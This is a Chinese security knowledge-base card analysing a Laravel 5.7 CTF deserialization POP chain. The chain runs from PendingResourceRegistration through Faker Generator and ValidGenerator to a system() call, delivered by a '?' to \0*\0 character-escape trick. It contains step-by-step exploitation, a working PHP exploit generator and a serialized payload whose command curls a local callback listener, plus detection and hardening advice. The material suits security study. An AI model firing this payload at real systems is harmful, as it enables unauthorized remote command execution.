---
id: web-php-deserialization-laravel57-pendingresourceregistration-faker-validgen-system-char-escape
title: Laravel 5.7 字符逃逸投递 POP 链：PendingResourceRegistration::__destruct 经 Faker Generator(validG)→ValidGenerator::format 的 call_user_func_array 执行 system
type: scenario
domain: web
path: web/php/deserialization
technique: laravel57-pendingresourceregistration-faker-validgenerator-system-char-escape
tags:
- php
- deserialization
- pop-chain
- laravel
- faker
- char-escape
- serialize
- call-user-func
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V985
  verified_at: '2026-11-21T01:06:47+08:00'
  notes: 已对照原文核对：PendingResourceRegistration::__destruct 中 if($this->name=admin) 为赋值恒真、registrar->edit(controller) 触发 Faker Generator::__call→format→getFormatter→validG->format，ValidGenerator::format 的 call_user_func_array 执行 system，与原文代码逐段一致；字符逃逸 ?↔\0*\0 的 221 个问号/442 字节对齐与最终 payload 一致；截图12显示 payload 投递后本机 http.server 记录 GET /qing，截图09为序列化对象图。Laravel 5.7 为 CTF 题目环境而非原文声明的影响版本区间，affected_versions 保持为空。与同入口 Laravel 9.1.8 register→file_put_contents 卡及既有字符逃逸原语卡均不同链，判 new。未在真实目标复测。
url: /docs/web/php/deserialization/web-php-deserialization-laravel57-pendingresourceregistration-faker-validgen-system-char-escape/
draft: false
kb_aliases:
- Laravel 反序列化
- PendingResourceRegistration 析构链
- Faker validG 链
- 转 \0*\0 字符逃逸: null
- Laravel 5.7 POP 链
---

## 一句话结论

Laravel 5.7 的 vendor 中存在一条完整 POP 链：`Illuminate\Routing\PendingResourceRegistration::__destruct()` 因源码把判断写成了赋值 `if($this->name='admin')` 而恒真，执行 `$this->registrar->edit($this->controller)`；`registrar` 设为 `Faker\Generator` 时触发其 `__call → format($method,$arguments)`，`format()` 先 `getFormatter()` 取出 `formatters['edit']`（可控为 `'system'`），再调用 `$this->validG->format($args,$arguments)`，而 `validG` 设为 `Faker\ValidGenerator` 时其 `format()` 直接 `call_user_func_array('system', ['<命令>'])`，实现命令执行。CTF 入口先 `serialize()` 再 `write()`（`\0*\0`→`?`）后 `read()`（`?`→`\0*\0`）再 `unserialize()`，攻击者用 `?` 的数量制造 2 倍长度差，从受控字符串属性逃逸并注入该对象图。

## 原理

- **入口类 PendingResourceRegistration**：`__destruct()` 源码为 `if($this->name='admin'){ $this->registrar->edit($this->controller); }`——单等号是赋值，条件恒真（作者原意应是比较）。`$registrar`、`$controller` 均可由反序列化数据控制。`registrar` 上不存在 `edit()` 方法时，PHP 转入其 `__call('edit', [$controller])`。同时入口 `filter()` 会拦截含 `admin` 子串的输入，但该判断是赋值、不依赖真实值，序列化串里的 `name` 写成 `"admi\6e"`（7 字节，避开关键字）即可。
- **Faker Generator 的 __call→format**：`Generator::__call($method,$attributes)` 返回 `$this->format($method,$attributes)`；`format($formatter,$arguments)` 中 `$args = $this->getFormatter($formatter)`，随后 `return $this->validG->format($args,$arguments);`。`getFormatter()` 在 `isset($this->formatters[$formatter])` 时原样返回映射值，因此 `formatters['edit']='system'` 让 `$args` 成为函数名；`validG` 属性可控，指向攻击者构造的对象。
- **ValidGenerator 收尾**：`Faker\ValidGenerator::format($formatter,$arguments)` 的实现就是 `return call_user_func_array($formatter,$arguments);`。于是 `validG` 设为 `ValidGenerator` 时，调用等价于 `call_user_func_array('system', ['<controller>'])`——`controller` 就是最后传给 `system` 的命令参数。
- **完整链**：`PendingResourceRegistration::__destruct → Generator::__call('edit', [controller]) → Generator::format('edit', [controller]) → getFormatter('edit')='system' → ValidGenerator::format('system', [controller]) → call_user_func_array('system', [controller])`。
- **字符逃逸投递**：挑战入口为 `$task=filter($_GET['task']); $player=new player($task); $w=write(serialize($player)); $r=unserialize(read($w));`。`write()` 把序列化串中的 `\0*\0`（protected 属性名前缀）替换成 `?`（缩短）；`read()` 再把 `?` 还原成 `\0*\0`（增长）。攻击者在 `player->user` 的值里放入 N 个 `?`：序列化时声明的长度按原始字符数计算，`read()` 后每个 `?` 变成 3 字节，解析器仍只按声明长度读取，多出的 2N 字节溢出到结构层。把 N 选为对齐尾部所需的偶数（原文 221 个 `?`，对应 442 字节），再在值末尾接 `";s:<len>:"<属性名>";<gadget 序列化>}`，溢出部分正好被解析成新的属性，注入完整对象图并闭合外层对象。
- **长度计算的坑**：`\0` 字节在文本编辑器/浏览器中可能显示为 3 个字符但 PHP 只算 1 个；原文先把 `%00` 替换成空格等长占位来计算长度，再替换回 `%00`，并选择偶数属性名（如 `qingx`）让总长度对齐。

## 触发条件

- 应用对不可信数据 `unserialize()`，且 vendor 中同时存在 Laravel 5.7 框架、`fzaninotto/faker`、`symfony/routing`（`PendingResourceRegistration`、`Faker\Generator/ValidGenerator` 可自动加载；faker 常见于 `require-dev`）。
- `PendingResourceRegistration` 的 `__destruct` 为题目/旧版中 `if($this->name='admin')` 的赋值写法（恒真）；若为正常比较，则需要让 `name` 真正等于 `admin`（此时要解决 filter 对 `admin` 的拦截）。
- 反序列化前存在改变长度的后处理（本文 `write()`/`read()` 的 `\0*\0`↔`?` 替换），否则字符逃逸不成立。
- 逃逸点所在属性可控，且攻击者知道序列化结构（属性名、顺序、长度）以精确对齐。
- `system` 等函数未被 `disable_functions` 禁用；`controller` 参数可控。

## 利用步骤

1. 审计入口：确认 `serialize → write(str_replace \0*\0→?) → read(str_replace ?→\0*\0) → unserialize` 的链路与 `filter` 关键字。
2. 全局搜索 `function __destruct` 找入口，发现 `PendingResourceRegistration` 的赋值判断；搜索 `addCollection`/`edit` 等不存在方法的分发点找 `__call`，定位 `Faker\Generator`。
3. 跟进 `Generator::format → getFormatter → validG->format`，确认 `formatters` 可把方法名映射为任意函数、`validG` 可指向 `ValidGenerator`，后者 `call_user_func_array` 收尾。
4. 用同名类构造对象图（`PendingResourceRegistration -> registrar=Generator(formatters['edit']='system', validG=ValidGenerator)`, `controller=<命令>`），`serialize()` 得到 payload。
5. 将 payload 嵌入 `player->user` 的值：计算需要溢出的字节数，前置 N 个 `?`，末尾接 `";s:5:"qingx";<payload>}` 之类的闭合片段；用占位替换法核对长度（`%00` 按 1 字节）。
6. 提交到 `?task=` 入口；`read()` 展开 `?` 后溢出部分被解析为注入属性，析构触发链并执行 `system('<命令>')`。
7. 用带外回调（如本机 HTTP 服务）确认命令执行；授权测试后清理。

## PoC

对象图生成（原文 exp，命令用带外回调验证）：

```php
<?php
namespace Illuminate\Routing {
class PendingResourceRegistration {
    protected $registrar;
    protected $name = "admi\\6e";            // 避开 filter 的 admin 关键字
    protected $controller = 'curl http://127.0.0.1:8833/qing';
    protected $options = array('test');
    public function __construct($registrar){ $this->registrar = $registrar; }
} }
namespace Faker {
class Generator {
    protected $providers = array();
    protected $formatters = array('edit'=>'system');
    public function __construct($vaildG){ $this->validG = new $vaildG(); }
}
class ValidGenerator {
    protected $validator; protected $maxRetries; protected $generator = null;
} }
namespace {
    echo serialize(new Illuminate\Routing\PendingResourceRegistration(new Faker\Generator("Faker\ValidGenerator")));
}
```

序列化串尾部（嵌入逃逸后的 `user`/`pass` 值，`%00` 对应 `\0`）：

```
";s:5:"qingx";O:46:"Illuminate\Routing\PendingResourceRegistration":4:{s:12:"%00*%00registrar";O:15:"Faker\Generator":3:{s:12:"%00*%00providers";a:0:{}s:13:"%00*%00formatters";a:1:{s:4:"edit";s:6:"system";}s:6:"validG";O:20:"Faker\ValidGenerator":3:{s:12:"%00*%00validator";N;s:13:"%00*%00maxRetries";i:10000;s:12:"%00*%00generator";N;}}s:7:"%00*%00name";s:7:"admi\6e";s:13:"%00*%00controller";s:31:"curl http://127.0.0.1:8833/qing";s:10:"%00*%00options";a:1:{i:0;s:4:"test";}}}
```

说明：前面加 221 个 `?`（原文按 442 字节对齐；实际数量需按目标序列化结构计算）后 URL 提交。原文 exp 的入口响应为错误页，命令执行以带外回调为准；本卡未在真实目标复跑。

## 变体与关联

- **入口变体（非预期解）**：`Symfony\Component\Routing\Loader\Configurator\ImportConfigurator::__destruct()` 的 `$this->parent->addCollection($this->route)` 同样能触发 `Faker\Generator::__call`，中段与 sink 完全复用本链（原文 exp2，带外回调已验证）。同入口在新版 Laravel 的另一种 Faker 链见 `[[web-php-deserialization-laravel832-importconfigurator-validgenerator-call-user-func-system]]`。
- **字符逃逸变体**：`?`↔`\0*\0` 只是“变长/变短”替换的一种；任何 `str_replace`/`preg_replace` 改变序列化串长度的后处理都可用于对齐逃逸，关联 `[[web-php-deserialization-str-replace-length-lengthening-pop-eval]]`、`[[web-php-deserialization-str-replace-length-shortening-escape]]`、`[[web-php-deserialization-char-escape-pop-dbctrl-sqli]]`。
- **同入口不同链**：`PendingResourceRegistration` 在 Laravel 9.1.8 的 `register()` 路径可接 `Faker\Generator→file_put_contents` 写 WebShell，见 `[[web-php-deserialization-laravel918-pendingresourceregistration-faker-file-put-contents]]`；本卡是 5.7 的 `edit()` 路径 + validG 链。
- **依赖前提**：faker 提示 `require-dev` 依赖进入生产 vendor 是这类链成立的关键，关联 `[[web-php-deserialization-codeception-runprocess-pop-chains]]` 的同类依赖治理问题。

## 检测与防御

- **修复**：禁止对不可信数据 `unserialize()`（改 JSON/`allowed_classes` 白名单）；不要对序列化串做任何改变长度的替换/转义；升级 Laravel 与 faker 到修复版本，生产 `composer install --no-dev` 移除 faker 等测试依赖。
- **代码层**：把 `if($x='admin')` 这类赋值误用改为 `===` 比较；入口关键字过滤不能作为安全边界。
- **检测**：请求中出现大量 `?`（`%3F`）或 `%00*%00`、`\0*\0` 特征；解码后含 `O:`、`s:` 序列化结构与 `PendingResourceRegistration`、`Faker\Generator`、`ValidGenerator`、`formatters`、`validG` 等类名；`unserialize` 调用栈出现上述类；PHP 日志中的 `call_user_func_array` 调用。
- **加固**：`disable_functions`、Web 进程最小权限；对序列化入口做类白名单与完整性 HMAC。
